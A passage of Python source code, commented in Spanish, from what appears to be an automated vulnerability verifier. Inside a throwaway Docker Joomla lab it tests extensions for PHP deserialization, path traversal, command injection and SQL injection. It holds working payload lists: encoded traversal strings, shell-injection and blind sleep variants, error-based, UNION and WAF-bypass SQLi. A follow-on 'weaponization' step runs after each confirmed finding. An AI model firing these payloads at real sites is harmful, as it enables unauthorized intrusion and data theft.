        "exec":       f"{gadget.exec_func}($this->{gadget.cmd_prop})",
        "call_func":  f"call_user_func($this->{gadget.func_prop}"
                      + (f", $this->{gadget.arg_prop})" if gadget.arg_prop else ")"),
        "eval_code":  f"eval($this->{gadget.code_prop})",
    }.get(gadget.gadget_type, gadget.gadget_type)
    step(f"gadget encontrado [{gadget.gadget_type}]: clase '{gadget.full_class_name}' en "
         f"{gadget.file}:{gadget.line} ({gadget.magic_method} -> {_gtype_desc})")
    if chain_entry_only:
        step(f"({len(chain_entry_only)} punto(s) de entrada de cadena POP adicionales "
             f"encontrados pero no accionables -- ver 'gadgets_cadena_candidatos' en evidence)")

    serial_param = serial_param_hint or _pick_param(parameters, _SERIAL_HINTS)

    lab = _Lab(_token())
    try:
        boot = _bootstrap_joomla_lab(lab, ext_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        secret = secrets.token_hex(16)
        canary_path = f"/tmp/binoracle_deser_{_token()}.txt"
        touch_cmd = f"touch {canary_path} && echo {secret} > {canary_path}"
        try:
            if gadget.gadget_type == "file_write":
                payload_obj = _build_deser_payload(gadget, file_path=canary_path, file_content=secret)
            elif gadget.gadget_type in ("exec", "call_func"):
                payload_obj = _build_deser_payload(gadget, cmd=touch_cmd)
            elif gadget.gadget_type == "eval_code":
                payload_obj = _build_deser_payload(
                    gadget, php_code=f"file_put_contents('{canary_path}','{secret}');")
            else:
                payload_obj = _build_deser_payload(gadget, cmd=touch_cmd)
        except ValueError as e:
            # build_payload() se nego a fabricar un payload funcional para este gadget (p.ej.
            # call_func sin arg_prop) -- hallazgo diagnostico, nunca un crash ni verified=True.
            detail, limitation = build_unweaponizable_diagnostic(gadget, e)
            res.detail = detail
            res.limitations.append(limitation)
            if chain_entry_only:
                res.evidence["gadgets_cadena_candidatos"] = chain_entry_evidence(chain_entry_only)
            res.ok = True
            return res
        m = (http_method or "POST").upper()
        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "gadget_clase": gadget.full_class_name, "gadget_tipo": gadget.gadget_type,
            "gadget_metodo": gadget.magic_method,
            "gadget_ubicacion": f"{gadget.file}:{gadget.line}", "canary_path": canary_path,
            "canary_secret": secret, "objeto_serializado": payload_obj,
            "serial_param": serial_param or "(cuerpo crudo)", "metodo": m, "endpoint": endpoint,
        })
        if chain_entry_only:
            res.evidence["gadgets_cadena_candidatos"] = chain_entry_evidence(
                chain_entry_only, include_visibility=False)

        tried = []
        found = False
        first_jdeser_sent: list = []

        def try_send(label, **kwargs):
            nonlocal found
            step(f"probando {m} {endpoint} ({label})...")
            try:
                resp_d = boot.sub_sess.request(m, boot.base_url + endpoint, timeout=20, **kwargs)
                if not first_jdeser_sent:
                    first_jdeser_sent.append(True)
                    _add_shot(boot, boot.base_url + endpoint, m, resp_d.status_code,
                              resp_d.text or "", f"petición deserialización Joomla — {label}")
            except Exception as e:
                tried.append({"modo": label, "error": str(e)})
                return
            time.sleep(1)
            r = lab.sh("exec", lab.joomla, "sh", "-c", f"cat {canary_path} 2>/dev/null", timeout=10)
            content = (r.stdout or "")
            present = secret in content
            tried.append({"modo": label, "secreto_presente": present})
            if present and not found:
                found = True
                res.evidence["modo_ganador"] = label
                res.evidence["contenido_fichero"] = content[:500]
                step(f"VERIFICADO: el fichero {canary_path} contiene el secreto exacto -- "
                     f"unserialize() reconstruyo el objeto y {gadget.magic_method} se ejecuto.")
                _add_shot(boot, boot.base_url + endpoint, m, 200,
                          f"canary: {content[:300]}",
                          f"VERIFICADO — deserialization Joomla, gadget={gadget.full_class_name}",
                          highlight=secret)

        if serial_param:
            payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
            payload[serial_param] = payload_obj
            try_send("parametro de formulario",
                     data=payload if m != "GET" else None,
                     params=payload if m == "GET" else None)
        if not found:
            try_send("cuerpo crudo", data=payload_obj.encode())

        res.evidence["intentos"] = tried
        if found:
            res.verified = True
            res.ok = True
            res.detail = (f"DESERIALIZATION confirmada ({res.evidence['modo_ganador']}): el "
                          f"objeto PHP serializado de la clase '{gadget.full_class_name}' se "
                          f"reconstruyo de verdad y su {gadget.magic_method} escribio el secreto "
                          f"exacto en {canary_path}")
        else:
            res.ok = True
            res.detail = (f"se encontro el gadget '{gadget.full_class_name}' en el codigo pero "
                          f"ninguna forma de mandarlo ({len(tried)} probadas) hizo que el "
                          f"fichero canario apareciera con el secreto -- la deserializacion no "
                          f"se confirmo")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        # Mismo fix que verify_joomla_account_takeover (ver su comentario) -- weaponizacion
        # tampoco se llamaba nunca aqui.
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_joomla_path_traversal(
    ext_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, path_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Nueva clase de Joomla ("poco a poco"): equivalente a verify_wordpress_path_traversal/
    verify_drupal_path_traversal (mismo patron de fichero canario con secreto aleatorio). Planta
    un secreto en una ruta REAL del sistema de ficheros del contenedor (fuera del docroot, via
    write_canary -- docker exec directo, no toca la extension ni la base de datos), y confirma
    que el endpoint lo filtra literal al pedirlo con varias profundidades/codificaciones de
    '../' -- no una deduccion por status code. Mismo catalogo de variantes que las versiones de
    WordPress/Drupal (URL-encoded, doble-encoded, backslash, bypass '....//' , null-byte), porque
    el sistema de ficheros subyacente (Linux) es el mismo; lo unico que cambia es que el usuario
    que ataca es un usuario Joomla autenticado de bajo privilegio (grupo 'Registered') en vez de
    un subscriber de WordPress o un usuario autenticado de Drupal.

    Decision de diseño: a diferencia de Drupal (*.routing.yml puede llevar un parametro de RUTA
    tipo '{uid}' resuelto por el propio enrutador de Symfony, ver _substitute_path_param en
    drupalverify.py), los componentes/plugins/modulos de Joomla leen la ruta/fichero objetivo
    casi siempre como un parametro normal de query/POST via JInput (nunca como argumento de
    metodo inyectado por un router) -- no existe un caso real que justifique portar
    _substitute_path_param() aqui, y la propia verify_drupal_path_traversal tampoco la usa."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(ext_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    path_param = path_param_hint or _pick_param(parameters, _PATH_HINTS)
    if not path_param:
        res.detail = "no se identifico el parametro que lleva la ruta/fichero objetivo"
        res.limitations.append("la verificacion de path-traversal necesita saber que parametro "
                               "lleva la ruta/nombre de fichero; afina 'parameters' en la "
                               "hipotesis del LLM o pasalo a mano (path_param_hint)")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_joomla_lab(lab, ext_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        secret = secrets.token_hex(16)
        canary_path = f"/tmp/binoracle_canary_{_token()}.txt"
        step(f"plantando fichero canario con un secreto aleatorio en {canary_path} (dentro del "
             f"propio contenedor, fuera del docroot)...")
        if not lab.write_canary(canary_path, secret):
            res.detail = f"no se pudo plantar el fichero canario en {canary_path}"
            return res
        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "path_param": path_param, "canary_path": canary_path, "canary_secret": secret,
            "metodo": (http_method or "GET").upper(), "endpoint": endpoint,
        })

        m = (http_method or "GET").upper()
        rel = canary_path.lstrip("/")
        depths = (2, 4, 6, 8, 10, 12)
        attempts = [rel, canary_path]
        attempts += [("../" * n) + rel for n in depths]
        attempts += [("..%2f" * n) + rel for n in depths]
        attempts += [("%2e%2e%2f" * n) + rel for n in depths]
        attempts += [("%252e%252e%252f" * n) + rel for n in depths]
        attempts += [("..\\" * n) + rel for n in depths]
        attempts += [("....//" * n) + rel for n in depths]
        attempts += [rel + "%00", canary_path + "%00"]

        found = False
        tried = []
        first_resp_captured = False
        for payload_value in attempts:
            payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
            payload[path_param] = payload_value
            step(f"probando {m} {endpoint} con {path_param}={payload_value!r}...")
            try:
                resp = boot.sub_sess.request(m, boot.base_url + endpoint,
                                   data=payload if m != "GET" else None,
                                   params=payload if m == "GET" else None, timeout=20)
            except Exception as e:
                tried.append({"payload": payload_value, "error": str(e)})
                continue
            if not first_resp_captured:
                # recorte del primer intento -- evidencia que lee el bucle de aprendizaje-y-
                # reintento del LLM cuando nada se confirma (mismo fix aplicado en
                # verify_drupal_path_traversal/verify_generic_path_traversal).
                res.evidence["respuesta_muestra_primer_intento"] = (resp.text or "")[:500]
                first_resp_captured = True
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                       "petición de control — path traversal", highlight="")
            tried.append({"payload": payload_value, "status": resp.status_code,
                          "secret_presente": secret in (resp.text or "")})
            if secret in (resp.text or ""):
                found = True
                res.evidence["payload_ganador"] = payload_value
                res.evidence["status_code_respuesta"] = resp.status_code
                res.evidence["respuesta_cuerpo_recorte"] = (resp.text or "")[:500]
                step(f"VERIFICADO: el secreto plantado aparecio literal en la respuesta con "
                     f"{path_param}={payload_value!r}.")
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                       f"VERIFICADO — secreto filtrado con {path_param}={payload_value!r}", highlight=secret)
                break
        res.evidence["intentos"] = tried
        if found:
            res.verified = True
            res.ok = True
            res.detail = (f"PATH TRAVERSAL confirmado: la peticion con {path_param}="
                          f"{res.evidence['payload_ganador']!r} devolvio el secreto exacto "
                          f"plantado en {canary_path} (fuera del docroot)")
        else:
            res.ok = True
            res.detail = (f"se probaron {len(tried)} variantes de ruta/codificacion para "
                          f"{path_param} y ninguna devolvio el secreto plantado -- el traversal "
                          f"no se confirmo (puede necesitar otra profundidad de '../', otra "
                          f"codificacion, o el endpoint/parametro no son los reales)")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        # Mismo patron ya aplicado hoy a verify_joomla_account_takeover/verify_joomla_deserialization
        # (y presente desde el principio en todos los verify_drupal_*): weaponizacion solo se
        # dispara si verified=True y no se habia anadido ya.
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_joomla_command_injection(
    ext_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, cmd_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Nueva clase de Joomla ("poco a poco"): equivalente a verify_wordpress_command_injection/
    verify_drupal_command_injection. Misma prueba dura (el payload pide `$(( a + b ))` para dos
    numeros aleatorios; si la SUMA, que nunca aparece en el payload enviado, sale en la respuesta,
    es prueba de ejecucion real de un shell remoto) y el mismo fallback ciego por temporizacion
    (sleep, exigiendo 2 repeticiones independientes por encima del umbral antes de contar como
    encontrado) cuando la salida nunca se refleja -- la logica de deteccion no depende del CMS,
    solo el laboratorio que la rodea."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(ext_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    cmd_param = cmd_param_hint or _pick_param(parameters, _CMD_HINTS)
    if not cmd_param:
        res.detail = "no se identifico el parametro que llega al comando del sistema"
        res.limitations.append("la verificacion de command injection necesita saber que "
                               "parametro llega al comando; afina 'parameters' en la hipotesis "
                               "del LLM o pasalo a mano (cmd_param_hint)")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_joomla_lab(lab, ext_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        a, b = secrets.randbelow(8000) + 1000, secrets.randbelow(8000) + 1000
        expected = a + b
        calc = f"$(( {a} + {b} ))"
        attempts = [
            f"; echo {calc}", f"| echo {calc}", f"&& echo {calc}", f"|| echo {calc}",
            f"\necho {calc}\n", f"\r\necho {calc}\r\n",
            f"`echo {calc}`", f"$(echo {calc})",
            f"' ; echo {calc} ; '", f'" ; echo {calc} ; "',
            f"' && echo {calc} && echo '", f'" && echo {calc} && echo "',
            f"' | echo {calc} #", f'" | echo {calc} #',
            f";echo${{IFS}}{calc}", f";echo%09{calc}",
            f"; powershell -c \"{calc}\"", f"| powershell -c \"{calc}\"",
            f"echo {calc}", calc,
        ]
        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "cmd_param": cmd_param, "a": a, "b": b, "suma_esperada": expected,
            "metodo": (http_method or "GET").upper(), "endpoint": endpoint,
        })

        m = (http_method or "GET").upper()
        pattern = re.compile(rf"(?<!\d){expected}(?!\d)")
        found = False
        tried = []
        first_resp_captured = False
        for payload_value in attempts:
            payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
            payload[cmd_param] = payload_value
            step(f"probando {m} {endpoint} con {cmd_param}={payload_value!r}...")
            try:
                resp = boot.sub_sess.request(m, boot.base_url + endpoint,
                                   data=payload if m != "GET" else None,
                                   params=payload if m == "GET" else None, timeout=20)
            except Exception as e:
                tried.append({"payload": payload_value, "error": str(e)})
                continue
            if not first_resp_captured:
                res.evidence["respuesta_muestra_primer_intento"] = (resp.text or "")[:500]
                first_resp_captured = True
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                       "petición de control — command injection", highlight="")
            matched = bool(pattern.search(resp.text or ""))
            tried.append({"payload": payload_value, "status": resp.status_code, "suma_presente": matched})
            if matched:
                found = True
                res.evidence["payload_ganador"] = payload_value
                res.evidence["status_code_respuesta"] = resp.status_code
                res.evidence["respuesta_cuerpo_recorte"] = (resp.text or "")[:500]
                step(f"VERIFICADO: la respuesta contiene {expected} (={a}+{b}), calculado por un "
                     f"shell remoto -- ese numero no aparece en el payload enviado.")
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                          f"VERIFICADO — RCE: suma {expected} en respuesta", highlight=str(expected))
                break
        res.evidence["intentos"] = tried

        sleep_evidence = None
        if not found:
            step("ninguna variante reflejo la suma; probando blind command injection por "
                 "temporizacion (sleep)...")
            base_payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
            base_payload[cmd_param] = "1"
            try:
                t_base0 = time.time()
                boot.sub_sess.request(m, boot.base_url + endpoint,
                                      data=base_payload if m != "GET" else None,
                                      params=base_payload if m == "GET" else None, timeout=20)
                baseline_s = time.time() - t_base0
            except Exception:
                baseline_s = None
            sleep_n = 6
            sleep_attempts = [f"; sleep {sleep_n}", f"| sleep {sleep_n}", f"`sleep {sleep_n}`",
                              f"$(sleep {sleep_n})", f"&& sleep {sleep_n}"]
            # Mismo estandar de rigor que verify_drupal_command_injection (y que la tecnica
            # hermana de timing-blind para SQLi): UNA sola medicion de tiempo es ruido de
            # red/servidor, no prueba -- se exigen 2 repeticiones independientes por encima del
            # umbral antes de contar como encontrado.
            # Cada payload cuesta hasta 2 peticiones de ~sleep_n+15s (2 repeticiones
            # independientes); sin deadline, 5 payloads pueden acercarse a ~210s de
            # tiempo real -- se respeta budget_s igual que la tecnica hermana de
            # timing-blind para SQLi en este mismo fichero (mas abajo).
            _cmdi_tb_deadline = t0 + budget_s
            for sp in sleep_attempts:
                if time.time() >= _cmdi_tb_deadline:
                    step("command injection blind/timing: presupuesto de tiempo agotado antes "
                         "de probar todos los payloads de sleep -- se omiten los restantes.")
                    break
                payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
                payload[cmd_param] = sp
                step(f"probando {m} {endpoint} con {cmd_param}={sp!r} (temporizacion, repeticion 1/2)...")
                try:
                    t0_s1 = time.time()
                    boot.sub_sess.request(m, boot.base_url + endpoint,
                                          data=payload if m != "GET" else None,
                                          params=payload if m == "GET" else None,
                                          timeout=sleep_n + 15)
                    elapsed_1 = time.time() - t0_s1
                except Exception:
                    continue
                delayed_1 = (baseline_s is not None and elapsed_1 - baseline_s >= sleep_n - 1.5)
                if not delayed_1:
                    sleep_evidence = {"payload": sp, "baseline_s": round(baseline_s, 2) if baseline_s else None,
                                      "elapsed_1_s": round(elapsed_1, 2), "retraso_consistente_2_repeticiones": False}
                    continue
                step(f"probando {m} {endpoint} con {cmd_param}={sp!r} (temporizacion, repeticion 2/2 "
                     f"para descartar ruido)...")
                try:
                    t0_s2 = time.time()
                    boot.sub_sess.request(m, boot.base_url + endpoint,
                                          data=payload if m != "GET" else None,
                                          params=payload if m == "GET" else None,
                                          timeout=sleep_n + 15)
                    elapsed_2 = time.time() - t0_s2
                except Exception:
                    continue
                delayed_2 = (baseline_s is not None and elapsed_2 - baseline_s >= sleep_n - 1.5)
                sleep_evidence = {"payload": sp, "baseline_s": round(baseline_s, 2) if baseline_s else None,
                                  "elapsed_1_s": round(elapsed_1, 2), "elapsed_2_s": round(elapsed_2, 2),
                                  "retraso_consistente_2_repeticiones": delayed_2}
                if delayed_2:
                    found = True
                    res.evidence["payload_ganador"] = sp
                    res.evidence["tecnica"] = "blind-timing"
                    step(f"VERIFICADO (blind/timing): la peticion con {sp!r} tardo "
                         f"{elapsed_1:.1f}s y {elapsed_2:.1f}s en 2 repeticiones independientes "
                         f"frente a {baseline_s:.1f}s de control.")
                    break
            res.evidence["blind_timing_intento"] = sleep_evidence

        if found:
            res.verified = True
            res.ok = True
            if res.evidence.get("tecnica") == "blind-timing":
                res.detail = (f"COMMAND INJECTION confirmada (blind/timing): la peticion con "
                              f"{cmd_param}={res.evidence['payload_ganador']!r} retraso la "
                              f"respuesta de forma consistente con 'sleep {sleep_n}' ejecutandose "
                              f"de verdad en un shell remoto")
            else:
                res.detail = (f"COMMAND INJECTION confirmada: la peticion con {cmd_param}="
                              f"{res.evidence['payload_ganador']!r} hizo que el servidor "
                              f"EJECUTARA {a}+{b} y devolviera {expected} en la respuesta")
        else:
            res.ok = True
            res.detail = (f"se probaron {len(tried)} variantes de inyeccion (aritmetica "
                          f"reflejada) y de timing ciega para {cmd_param}, y ninguna confirmo la "
                          f"suma esperada ({a}+{b}={expected}) ni un retraso consistente -- la "
                          f"inyeccion de comandos no se confirmo")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_joomla_sqli(
    ext_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, sqli_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Equivalente Joomla de verify_wordpress_sqli/verify_drupal_sqli. Mismas CUATRO tecnicas, de
    mas a menos dura (ver la version de WordPress para el razonamiento completo):
    1) error-based (extractvalue/updatexml) en varios contextos de comillas/comentario.
    2) UNION-based (fuerza bruta de columnas) si error-based no filtro nada.
    3) boolean-blind diferencial, y 4) time-based blind (SLEEP) como ultimo recurso.

    El laboratorio de Joomla SOLO soporta MySQL en este proyecto (ver `_MYSQL_IMAGE = "mysql:8.0"`
    arriba) -- a diferencia de drupalverify.py, que tiene una rama PostgreSQL para CVEs reales que
    solo existen en ese camino de consulta, aqui esa rama no aplica y se omite por completo.

    Ground-truth REAL (mejora deliberada frente a la version Drupal, que solo compara un regex de
    version contra ruido de baseline sin confirmar nada por consulta directa): antes de atacar, se
    lee la version REAL del motor MySQL con `lab.mysql_query("SELECT VERSION();")` -- la MISMA
    tecnica de control que usa verify_joomla_account_takeover para confirmar un account-takeover
    (releer el estado real por SQL directo en vez de fiarse del codigo HTTP). Un payload
    error-based/UNION-based solo se considera "ganador" si la cadena de version que aparecio en la
    respuesta (y que NO estaba en la respuesta de control) coincide con esa version real leida por
    SQL directo -- no solo "parece una version" por regex, sino que ES la version real confirmada
    por una fuente independiente del canal HTTP que se esta atacando. Esto cierra un hueco real: un
    modulo Joomla cualquiera podria imprimir su PROPIO numero de version (p.ej. "8.0.3" de alguna
    libreria) en la pagina, que un regex ingenuo confundiria con la version del motor; comparar
    contra la lectura SQL directa elimina ese falso positivo.

    Deliberadamente NO porta `json_key_envelope`/`extra_setup_script` de verify_drupal_sqli: ambos
    son parches de UN SOLO CVE real de Drupal (CVE-2026-15081/location_selector, un modulo de
    Views con una forma de inyeccion muy especifica dentro de JSON y una precondicion de
    campo+nodo+View que solo ese modulo necesitaba) sin equivalente generico conocido en Joomla --
    anadirlos aqui seria codigo muerto hasta que un CVE real de Joomla los necesite (ver la regla
    del proyecto: nada hardcodeado a un CVE concreto, y tambien nada especulativo sin caso real)."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(ext_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    params_list = list(parameters.keys()) if isinstance(parameters, dict) else list(parameters or [])
    sqli_param = sqli_param_hint or _pick_param(parameters, _SQLI_HINTS) or (params_list[0] if params_list else "")
    if not sqli_param:
        res.detail = "no se identifico el parametro a inyectar"
        res.limitations.append("la verificacion de SQLi necesita al menos un parametro; afina "
                               "'parameters' en la hipotesis del LLM o pasalo a mano "
                               "(sqli_param_hint)")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_joomla_lab(lab, ext_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        step("leyendo la version real del motor MySQL por consulta SQL directa "
             "(ground-truth independiente del canal HTTP que se va a atacar)...")
        real_version = lab.mysql_query("SELECT VERSION();")
        if not real_version:
            res.detail = "no se pudo leer VERSION() real del motor por SQL directo (ground-truth)"
            return res
        res.evidence["mysql_version_ground_truth"] = real_version
        step(f"version real confirmada por SQL directo: {real_version}")

        m = (http_method or "GET").upper()
        base_params = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "1")
        orig_value = str(base_params.get(sqli_param) or "1")

        def send(val):
            payload = dict(base_params)
            payload[sqli_param] = val
            return boot.sub_sess.request(m, boot.base_url + endpoint,
                               data=payload if m != "GET" else None,
                               params=payload if m == "GET" else None, timeout=20)

        res.evidence.update({"login_bajo_privilegio": boot.sub_user,
                             "login_bajo_privilegio_password": boot.sub_pass,
                             "sqli_param": sqli_param, "metodo": m, "endpoint": endpoint})

        step("peticion de control (sin inyeccion)...")
        try:
            base_resp = send(orig_value)
        except Exception as e:
            res.detail = f"la peticion de control fallo: {e}"
            return res
        base_len = len(base_resp.text or "")
        res.evidence["respuesta_control_recorte"] = (base_resp.text or "")[:500]
        step("capturando pantalla: petición de control SQLi (sin inyección, respuesta base)...")
        _add_shot(boot, boot.base_url + endpoint, m, base_resp.status_code, base_resp.text or "",
                  f"Petición de control SQLi ({m} {endpoint}) — sin inyección, respuesta base",
                  f"SQLi control request ({m} {endpoint}) — no injection, baseline")
        version_noise = set(re.findall(r"\b\d\.\d{1,2}\.\d{1,3}\b", base_resp.text or ""))
        contexts = ["'", '"', "", "')", '")']
        comments = ["-- -", "#"]

        def _is_confirmed_by_ground_truth(new_versions: set) -> Optional[str]:
            """Solo cuenta como filtrada la version que SI aparece dentro de la cadena real leida
            por SQL directo (real_version puede traer sufijos, p.ej. '8.0.35-0ubuntu0.22.04.1') --
            comprobar 'in' en vez de igualdad exacta evita un falso negativo por ese sufijo sin
            abrir la puerta a un falso positivo (el regex ya exige el patron X.Y.Z completo)."""
            for v in sorted(new_versions):
                if v in real_version:
                    return v
            return None

        def _waf_expand_sqli_payloads(orig: str, fn: str, ctx: str, cm: str) -> list:
            """WAF-bypass variants of an error-based SQLi payload. Generic."""
            base = f"{orig}{ctx} AND {fn}{cm}"
            variants = [
                f"{orig}{ctx}/**/AND/**/{fn}{cm}",
                "".join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(
                    f"{orig}{ctx} AND {fn}{cm}")),
                f"{orig}{ctx} AND {fn.replace('extractvalue', '/*!50000extractvalue*/').replace('updatexml', '/*!50000updatexml*/')}{cm}",
                f"{orig}{ctx}\tAND\t{fn}{cm}",
                f"{orig}{ctx} AND {fn.replace('0x7e,version()', 'char(126),version()')}{cm}",
            ]
            seen = {base}
            return [v for v in variants if v not in seen and not seen.add(v)][:5]

        step("probando error-based (extractvalue/updatexml) contra la version real (ground-truth)...")
        error_tried = []
        error_found = None
        for ctx in contexts:
            for fn in ("extractvalue(1,concat(0x7e,version()))", "updatexml(1,concat(0x7e,version()),1)"):
                for cm in comments:
                    payload_val = f"{orig_value}{ctx} AND {fn}{cm}"
                    try:
                        r = send(payload_val)
                    except Exception as e:
                        error_tried.append({"payload": payload_val, "error": str(e)})
                        continue
                    new_versions = set(re.findall(r"\b\d\.\d{1,2}\.\d{1,3}\b", r.text or "")) - version_noise
                    confirmed_v = _is_confirmed_by_ground_truth(new_versions)
                    error_tried.append({"payload": payload_val, "status": r.status_code,
                                        "version_nueva": sorted(new_versions),
                                        "confirmada_por_sql_directo": confirmed_v})
                    if confirmed_v:
                        error_found = (payload_val, confirmed_v, r)
                        break
                if error_found:
                    break
            if error_found:
                break

        # WAF bypass round when standard payloads failed and budget allows
        import time as _time_waf_j
        if not error_found and (budget_s - (_time_waf_j.time() - t0)) > 60:
            step("error-based estandar fallo — intentando variantes WAF-bypass...")
            waf_tried = []
            for ctx in contexts:
                for fn in ("extractvalue(1,concat(0x7e,version()))",
                           "updatexml(1,concat(0x7e,version()),1)"):
                    for cm in comments:
                        for waf_p in _waf_expand_sqli_payloads(orig_value, fn, ctx, cm):
                            try:
                                r = send(waf_p)
                            except Exception as e:
                                waf_tried.append({"payload": waf_p, "error": str(e)})
                                continue
                            new_versions = (set(re.findall(r"\b\d\.\d{1,2}\.\d{1,3}\b", r.text or ""))
                                            - version_noise)
                            confirmed_v = _is_confirmed_by_ground_truth(new_versions)
                            waf_tried.append({"payload": waf_p, "status": r.status_code,
                                              "version_nueva": sorted(new_versions),
                                              "confirmada_por_sql_directo": confirmed_v})
                            if confirmed_v:
                                error_found = (waf_p, confirmed_v, r)
                                break
                            if (budget_s - (_time_waf_j.time() - t0)) <= 15:
                                break
                        if error_found:
                            break
                    if error_found:
                        break
                if error_found:
                    break
            error_tried.extend(waf_tried)
            if error_found:
                step("WAF bypass exitoso: variante obfuscada funciono")
            else:
                step(f"WAF bypass: {len(waf_tried)} variantes probadas, ninguna filtro la version real")

        if error_found:
            payload_val, mysql_version, r = error_found
            res.verified = True
            res.ok = True
            res.evidence["tecnica"] = "error-based"
            res.evidence["payload_ganador"] = payload_val
            res.evidence["mysql_version_extraida"] = mysql_version
            res.evidence["status_code_respuesta"] = r.status_code
            res.evidence["respuesta_cuerpo_recorte"] = (r.text or "")[:500]
            res.evidence["error_based_intentos"] = error_tried
            res.detail = (f"SQLI confirmada (error-based): el mensaje de error incluyo la "
                          f"version real de la base de datos ({mysql_version}), confirmada "
                          f"independientemente por consulta SQL directa (ground-truth)")
            step(f"VERIFICADO (error-based): version real del motor filtrada: {mysql_version}")
            step("capturando pantalla: SQLi error-based verificado...")
            _add_shot(boot, boot.base_url + endpoint, m, r.status_code, r.text or "",
                      f"VERIFICADO — SQLi error-based, versión BD filtrada: {mysql_version}",
                      f"VERIFIED — SQLi error-based, DB version leaked: {mysql_version}",
                      highlight=mysql_version)
            res.evidence["screenshots"] = boot.shots
            return res
        res.evidence["error_based_intentos_resumen"] = (f"{len(error_tried)} combinaciones "
                                                         f"probadas, ninguna filtro la version real")

        step("error-based no filtro nada; probando UNION-based (fuerza bruta de columnas) "
             "contra la version real (ground-truth)...")
        union_tried = []
        union_found = None
        for ctx in contexts:
            for cm in comments:
                for n in range(1, 9):
                    for pos in range(n):
                        cols = ["NULL"] * n
                        cols[pos] = "version()"
                        payload_val = f"{orig_value}{ctx} UNION SELECT {','.join(cols)}{cm}"
                        try:
                            r = send(payload_val)
                        except Exception as e:
                            union_tried.append({"payload": payload_val, "error": str(e)})
                            continue
                        new_versions = set(re.findall(r"\b\d\.\d{1,2}\.\d{1,3}\b", r.text or "")) - version_noise
                        confirmed_v = _is_confirmed_by_ground_truth(new_versions)
                        union_tried.append({"payload": payload_val, "status": r.status_code,
                                            "version_nueva": sorted(new_versions),
                                            "confirmada_por_sql_directo": confirmed_v})
                        if confirmed_v:
                            union_found = (payload_val, confirmed_v, r)
                            break
                    if union_found:
                        break
                if union_found:
                    break
            if union_found:
                break

        if union_found:
            payload_val, mysql_version, r = union_found
            res.verified = True
            res.ok = True
            res.evidence["tecnica"] = "union-based"
            res.evidence["payload_ganador"] = payload_val
            res.evidence["mysql_version_extraida"] = mysql_version
            res.evidence["status_code_respuesta"] = r.status_code
            res.evidence["respuesta_cuerpo_recorte"] = (r.text or "")[:500]
